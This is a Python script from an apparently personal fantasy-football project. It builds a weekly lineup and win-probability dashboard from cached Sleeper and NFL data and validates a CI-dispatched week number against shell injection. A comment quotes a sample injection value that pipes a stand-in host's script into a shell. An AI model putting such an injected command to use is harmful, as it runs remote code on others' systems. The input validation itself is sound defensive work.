"""Render the weekly decision dashboard from the season cache. OFFLINE.

    PYTHONPATH=src python scripts/weekly/dashboard.py            # prints a summary
    PYTHONPATH=src python scripts/weekly/dashboard.py --write    # + HTML/JSON under data/outputs/dashboard/
    PYTHONPATH=src python scripts/weekly/dashboard.py --write --anonymous --no-archive

Reads only what `pull_week.py` and `sleeper_sync.py` cached; never opens a
socket (tests/test_dashboard_cli.py breaks the socket and renders). The
page states the as-of time of every input, lists every degradation before
any number, and ABSTAINS — per row, per section — wherever the inputs
cannot support a number.

The projections are the rule #5 BASELINE and are labelled so on the page.
P(win) is the closed form from gridiron.winprob under its tested calibration:
CALIBRATED (a tested factor applied), TESTED (tested, no factor needed), or
UNCALIBRATED when nothing tested is on file.
"""
from __future__ import annotations

import argparse
import os
import re
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pandas as pd

from gridiron import ingest as ing
from gridiron import designations, props, propsfeed
from gridiron import ros
from gridiron.dashboard import build_dashboard
from gridiron.freshness import WeekContext
from gridiron.ids import Crosswalk, nflverse_team, sleeper_gsis_overlay
from gridiron.league_config import (MY_SLEEPER_USERNAME, SEASON_YEAR,
                                    SETTINGS_VERIFIED)
from gridiron.livesync import current_snapshot
from gridiron.paths import LEDGER, OUTPUTS, ensure_dirs
from gridiron.render_week import EXIT_SEASON_OVER, resolve_render_week
from gridiron.scoring import ScoringCoverage, scoring_coverage
from gridiron.models import advanced as adv_model
from gridiron.shadow import read_shadow
from gridiron.usage import player_weeks, weeks_present
from gridiron.sleeper import find_owner_id, player_map_status_note

#: Every source this dashboard READS (same rule as report.py: if a value
#: from a source reaches the page, its as-of line is on the page).
#: tests/test_dashboard_cli.py re-derives this from the file's syntax.
SOURCES = ("sleeper_league", "sleeper_players", "injuries", "schedules",
           "weekly_stats", "snap_counts", "crosswalk")

DASHBOARD_DIR = OUTPUTS / "dashboard"

#: A scheduled cloud build may be dispatched for a specific week. The value
#: arrives from `workflow_dispatch`, which means it is whatever text the
#: dispatcher typed — it is INPUT, not configuration. It is read from the
#: environment rather than interpolated into the job's shell command, because
#: `${{ inputs.week }}` pasted into a `run:` block is executed by the shell
#: before Python ever sees it: `3; curl evil.sh | sh` is a valid string in
#: that box. Passing it through the environment makes it a value, and the
#: validation below is what turns a value into a week.
WEEK_ENV = "GRIDIRON_WEEK"

#: Sleeper numbers the regular season 1-18 and runs playoff weeks past it.
#: The ceiling is deliberately loose and the floor is not: week 0 and negative
#: weeks are not weeks, and anything outside the range is refused rather than
#: clamped, because a clamped week renders a confident page about the wrong
#: games.
WEEK_MIN, WEEK_MAX = 1, 22

_ASCII_WEEK = re.compile(r"[0-9]{1,2}")


def week_from_env(raw: str | None) -> int | None:
    """Validate a dispatched week. Returns None when none was given.

    Refuses anything that is not a bare non-negative integer in range. The
    offending text is echoed with `!r` so a log shows exactly what arrived,
    quoted, as the data it is — never re-emitted into a command.
    """
    if raw is None:
        return None
    text = raw.strip()
    if not text:
        return None
    # `str.isdigit()` is true for Arabic-Indic and other non-ASCII digits,
    # which `int()` then happily converts — so a week could arrive spelled in
    # a script nobody typed on purpose. Accept ASCII digits and nothing else.
    if not _ASCII_WEEK.fullmatch(text):
        raise SystemExit(
            f"REFUSING: {WEEK_ENV}={raw!r} is not a week. Expected a plain "
            f"integer between {WEEK_MIN} and {WEEK_MAX}; this value was treated "
            f"as data and no part of it was run or passed on.")
    week = int(text)
    if not (WEEK_MIN <= week <= WEEK_MAX):
        raise SystemExit(
            f"REFUSING: {WEEK_ENV}={raw!r} is outside weeks "
            f"{WEEK_MIN}-{WEEK_MAX}.")
    return week


def kickoffs_for(schedule: pd.DataFrame | None, week: int) -> list[datetime]:
    from gridiron.lineup import kickoff_index

    idx = kickoff_index(schedule, week)
    return sorted(set(idx.kickoffs.values())) if idx else []


#: How deep each position's ROS list goes in the record (plus every player
#: of the owner's and every free agent in those depths).
ROS_DEPTH = {"QB": 30, "RB": 60, "WR": 72, "TE": 30, "K": 24, "DEF": 32}


def watch_reserve(inputs: dict | None, week: int, now: datetime) -> dict:
    """The NFL reserve list for the free-agent watch, with the roster week it
    is from — only from model inputs young enough for the model itself to
    use (`advanced.MAX_INPUT_AGE_DAYS`); otherwise unknown, never stale."""
    unknown = {"nfl_reserve": None, "nfl_reserve_week": None}
    meta = (inputs or {}).get("meta") or {}
    try:
        fetched = datetime.fromisoformat(str(meta.get("fetched_at")))
    except (TypeError, ValueError):
        return unknown
    if fetched.tzinfo is None or now - fetched > timedelta(days=adv_model.MAX_INPUT_AGE_DAYS):
        return unknown
    frame = inputs.get("reserve")
    ids = adv_model.reserve_ids(frame, week)
    if ids is None:
        return unknown
    return {"nfl_reserve": ids,
            "nfl_reserve_week": int(frame.loc[frame["week"] <= int(week), "week"].max())}


def ros_block(*, weeks, schedule, injuries, directory, season, week, players, crosswalk,
              snapshot, owner_id, teams) -> dict:
    """The record's `ros` block: ranked rest-of-season lines by position.
    Other rosters are labelled `rostered`, never by manager (the record is
    public). Any failure is reported in the block, never raised."""
    try:
        positions = {}
        for sid, rec in players.items():
            gid = crosswalk.gsis(sid)
            if gid and isinstance(rec, dict) and rec.get("position"):
                positions[gid] = str(rec["position"]).upper()
        out_ids = set()
        if injuries is not None and len(injuries) and "report_status" in injuries:
            wk = injuries.loc[(injuries["week"] == week)
                              & (injuries["report_status"].astype(str).str.upper() == "OUT")]
            out_ids = {str(g) for g in wk["gsis_id"].dropna()}
        inputs = adv_model.load_inputs(directory, season)
        table, status = ros.build_table(
            weeks=None if weeks is None else weeks.loc[weeks["week"] < week],
            schedule=schedule, injuries=injuries, inputs=inputs, week=week,
            positions=positions, teams=teams, out=out_ids,
            reserve=(inputs or {}).get("reserve"))
        if len(table) == 0:
            return {"status": status, "players": []}
        table = ros.ownership(table, snapshot=snapshot, players=players,
                              crosswalk=crosswalk, owner_id=owner_id)
        keep = (table["pos_rank"] <= table["position"].map(ROS_DEPTH).fillna(30)) \
            | (table["held_by"] == "MINE")
        cols = ["sleeper_id", "gsis_id", "name", "position", "team", "held_by", "pos_rank",
                "ros", "ros_pg", "playoff", "games_left", "byes", "method", "next_week",
                "reserve_since", "last_game", "idle_games", "weeks"]
        return {"status": status, "from_week": week, "through_week": ros.HORIZON_END,
                "playoff_weeks": list(ros.PLAYOFF_WEEKS),
                "note": "points, not ΔP(win): for holds, drops and trades; the page "
                        "still makes every lineup call",
                "players": table.loc[keep, cols].to_dict("records")}
    except Exception as exc:                                  # noqa: BLE001
        import traceback
        print(f"[ros] rankings failed: {type(exc).__name__}: {exc}", file=sys.stderr)
        traceback.print_exc(file=sys.stderr)
        return {"status": f"ROS rankings failed: {type(exc).__name__}: {exc}", "players": []}




def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--season", type=int, default=SEASON_YEAR)
    ap.add_argument("--week", type=int, default=None,
                    help="report week; defaults to Sleeper's current week")
    ap.add_argument("--owner", default=MY_SLEEPER_USERNAME)
    ap.add_argument("--cache-root", type=Path, default=None)
    ap.add_argument("--out-dir", type=Path, default=None,
                    help="where to write the HTML/JSON (default data/outputs/dashboard/)")
    ap.add_argument("--archive-root", type=Path, default=None,
                    help="where decision archives go (default data/ledger/decisions/)")
    ap.add_argument("--write", action="store_true", help="write HTML + JSON")
    ap.add_argument("--no-archive", action="store_true",
                    help="do not write the decision-time archive")
    ap.add_argument("--anonymous", action="store_true",
                    help="omit the league name from the page")
    ap.add_argument("--now", default=None,
                    help="ISO-8601 UTC instant to render AS OF (locks, freshness); "
                         "default: now")
    ap.add_argument("--fail-on-degraded", action="store_true")
    ap.add_argument("--grades-dir", type=Path, default=None,
                    help="season grade ledger folder for the report card "
                         "(default data/ledger/grades)")
    ap.add_argument("--props-root", type=Path, default=None,
                    help="the prop collector's derived folder (record-only market_v1 "
                         "contender; default <cache root>/props/derived)")
    ap.add_argument("--feed-log", type=Path, default=None,
                    help="append the record's starter_feed changes to this CSV (the cloud's "
                         "carried log, #29 item 2; record-only, best effort)")
    args = ap.parse_args(argv)

    if not SETTINGS_VERIFIED:
        print("REFUSING: league_config.SETTINGS_VERIFIED is False (rule #1).",
              file=sys.stderr)
        return 3

    now = (datetime.fromisoformat(args.now) if args.now else datetime.now(timezone.utc))
    if now.tzinfo is None:
        now = now.replace(tzinfo=timezone.utc)
    directory = ing.season_cache(args.season, args.cache_root)
    manifest = ing.Manifest.load(directory, args.season)
    if not manifest.entries:
        print(f"No ingest manifest at {directory}. Run:\n"
              f"  PYTHONPATH=src python scripts/ingest/pull_week.py", file=sys.stderr)
        return 2
    if manifest.season != args.season:
        print(f"REFUSING: the cache at {directory} is season {manifest.season}, "
              f"not {args.season}.", file=sys.stderr)
        return 2

    snap_path = current_snapshot(directory, manifest)
    snapshot = manifest.read_json("sleeper_league") or {}
    if not snapshot and snap_path is not None:
        import json
        snapshot = json.loads(snap_path.read_text(encoding="utf-8"))
    state = snapshot.get("state") or {}
    state_season = int(state.get("season") or args.season)
    if state_season != args.season:
        print(f"REFUSING: the cached Sleeper snapshot is season {state_season}, "
              f"the requested dashboard is {args.season}.", file=sys.stderr)
        return 2
    dispatched = week_from_env(os.environ.get(WEEK_ENV))
    owner_id = find_owner_id(snapshot, args.owner)
    if owner_id is None:
        print(f"Owner {args.owner!r} not found in the cached league users.",
              file=sys.stderr)
        return 2
    report_week = resolve_render_week(state, args.week, dispatched_week=dispatched)
    if report_week is None:
        return EXIT_SEASON_OVER
    if report_week < 1:
        print(f"No in-season week to render: Sleeper state is season {state_season}, "
              f"week {state.get('week')!r}. Pass --week for a past week.", file=sys.stderr)
        return 2

    schedule = manifest.read_frame("schedules")
    weekly = manifest.read_frame("weekly_stats")
    snaps = manifest.read_frame("snap_counts")
    injuries = manifest.read_frame("injuries")
    players = manifest.read_json("sleeper_players") or {}

    ctx = WeekContext.build(
        season=state_season, report_week=report_week,
        stats_weeks=weeks_present(weekly) if weekly is not None else (),
        kickoffs=kickoffs_for(schedule, report_week), now=now)
    sources = manifest.freshness_report(SOURCES, now=now, required_week=report_week)
    # The newest injury tags in the cache, dated by when they were read.
    shadow = read_shadow(directory, season=state_season, week=report_week)
    players, sources, tag_read = designations.refresh(players, sources, shadow, now=now)

    cross_path = manifest.file("crosswalk")
    crosswalk = Crosswalk.from_csv(cross_path) if cross_path else Crosswalk({}, {})
    if players:
        crosswalk = crosswalk.with_overlay(sleeper_gsis_overlay(players))
    coverage = (scoring_coverage(weekly.columns) if weekly is not None
                else ScoringCoverage())

    weeks = None
    if weekly is not None and len(weekly):
        skill = weekly.loc[weekly["position"].isin(["QB", "RB", "WR", "TE", "K"])]
        weeks = player_weeks(skill, snaps, crosswalk)

    # The advanced model (gridiron.models.advanced): its inputs sit beside the
    # cache (the pull step writes them); missing inputs keep the baseline and
    # the page says which model ran. Sleeper's team for each player overrides
    # the last team in the box scores (a trade the frames have not seen).
    teams = {}
    for sid, rec in players.items():
        gid = crosswalk.gsis(sid)
        if gid and isinstance(rec, dict) and rec.get("team"):
            teams[gid] = nflverse_team(rec.get("team"))
    adv_inputs = adv_model.load_inputs(directory, state_season)
    advanced = adv_model.build_context(
        weeks=weeks, inputs=adv_inputs,
        injuries=injuries, schedule=schedule, week=report_week, teams=teams, now=now)

    # The prop market's derived consensus for this week (the props-collect
    # workflow's cache, restored read-only), for the record-only market_v1
    # contender. A file for another season or week, or an unreadable one, is
    # no file. It never reaches the page's numbers.
    props_root = args.props_root or (
        props.DERIVED_ROOT if args.cache_root is None
        else Path(args.cache_root) / props.DERIVED_ROOT.relative_to(props.RESEARCH_CACHE))
    market_blob = props.read_derived(props_root, state_season, report_week)
    market, market_error = None, ""
    if market_blob is not None:
        try:
            market = props.MarketWeek(market_blob)
        except Exception as exc:  # noqa: BLE001 — record-only: never stops the board
            market_error = type(exc).__name__

    dash = build_dashboard(
        context=ctx, sources=sources, snapshot=snapshot, sleeper_players=players,
        crosswalk=crosswalk, weeks=weeks, schedule=schedule, injuries=injuries,
        scoring=coverage, owner_id=owner_id, now=now,
        archive_root=args.archive_root, write_archive_file=not args.no_archive,
        # A player-map budget that needs a person (RECOVERY NEEDED) is said on
        # the page, not only in the pull step's log.
        extra_notes=(player_map_status_note(directory),),
        # Sleeper's projection for the same players (gridiron.shadow).
        shadow=shadow,
        advanced=advanced,
        # The free-agent watch only (gridiron.notable): last season's box
        # scores and who is on an NFL reserve list. Neither feeds a projection.
        prior_weekly=(adv_inputs or {}).get("prior_weekly"),
        market=market,
        # The consensus player-props feed the page blends into the stack
        # (gridiron.propsfeed; owner decision 2026-12-13). Missing or stale:
        # the stack alone, said in the model status.
        props_feed=propsfeed.read_feed(directory, season=state_season, week=report_week),
        **watch_reserve(adv_inputs, report_week, now))

    # The report card: every graded week of the season, from the ledger the
    # grading step keeps (counts only). Read after the build, so the archive
    # this run froze never carries a grade.
    from dataclasses import replace as _replace
    from gridiron import grading
    grades_dir = args.grades_dir or (LEDGER / "grades")
    dash = _replace(dash, report_card=grading.report_card(
        grading.read_ledger(grades_dir / f"season{state_season}.csv"), state_season))

    # Summary to stdout: no player names, so a log of this run exposes nothing.
    print(f"{ctx.headline()} | evidence boundary wk{ctx.evidence_boundary}")
    print("DEGRADED" if dash.degraded else "All inputs current.")
    print(f"projection model: {advanced.status}")
    print(tag_read.line())
    detail = (dash.contenders or {}).get("market_v1_detail") or {}
    if market_error:
        said = f"week-{report_week} prop file unreadable ({market_error})"
    elif market is None:
        said = f"no week-{report_week} prop file"
    elif detail.get("error"):
        said = str(detail["error"])
    else:
        said = (f"{detail.get('projected', 0)} player(s) from "
                f"{detail.get('snapshot_games', 0)} game snapshot(s)")
    print(f"market contender (record-only): {said}")
    for n in dash.notes:
        print(f"  - {n}")
    print(f"projected roster rows: {sum(1 for p in dash.roster if p.projected)}/{len(dash.roster)}")
    m = dash.matchup
    if m is None:
        print(f"matchup: {dash.matchup_reason}")
    else:
        pw = "abstained" if m.pwin is None else f"{m.pwin:.0%} ({m.calibration.short})"
        print(f"matchup vs roster #{m.opponent_roster_id}: {m.my_mean:.1f}±{m.my_sd:.1f} "
              f"vs {m.opp_mean:.1f}±{m.opp_sd:.1f}; P(win) {pw}")
    print(f"start/sit: {dash.plan.abstained or f'current {dash.plan.current_points:.1f}, best legal {dash.plan.best_points:.1f}, {len(dash.plan.alternatives)} alternative(s)'}")
    print(f"upgrades: {dash.board.abstained or f'{len(dash.board.upgrades)} pair(s) from a pool of {dash.board.pool_size}'}")
    print(f"evaluation: {dash.evaluation.verdict()}")
    if dash.archive:
        print(f"archive: {dash.archive}")

    if args.feed_log is not None:
        # record-only and best effort: a failed log never costs the page
        try:
            from gridiron.shadow import append_feed_log
            n = append_feed_log(args.feed_log, dash.record().get("starter_feed"),
                                dash.generated)
            print(f"[dashboard] starter feed log: {n} change(s) -> {args.feed_log}",
                  file=sys.stderr)
        except Exception as exc:                                   # noqa: BLE001
            print(f"[dashboard] starter feed log not written: {exc}", file=sys.stderr)

    if args.write:
        ensure_dirs()
        out_dir = args.out_dir or DASHBOARD_DIR
        out_dir.mkdir(parents=True, exist_ok=True)
        html = dash.to_html(include_names=not args.anonymous)
        import json
        record = dash.record()
        # Rest-of-season rankings (gridiron.ros) ride in the record for the
        # weekly routine; best effort — they can never break or change the page.
        record["ros"] = ros_block(
            weeks=weeks, schedule=schedule, injuries=injuries, directory=directory,
            season=state_season, week=report_week, players=players, crosswalk=crosswalk,
            snapshot=snapshot, owner_id=owner_id, teams=teams)
        for stem in (f"week{report_week:02d}_dashboard", "dashboard_latest"):
            (out_dir / f"{stem}.html").write_text(html, encoding="utf-8")
            (out_dir / f"{stem}.json").write_text(
                json.dumps(record, indent=1, default=str), encoding="utf-8")
            print(f"[dashboard] wrote {out_dir / (stem + '.html')}", file=sys.stderr)

    return 1 if (args.fail_on_degraded and dash.degraded) else 0


if __name__ == "__main__":
    sys.exit(main())
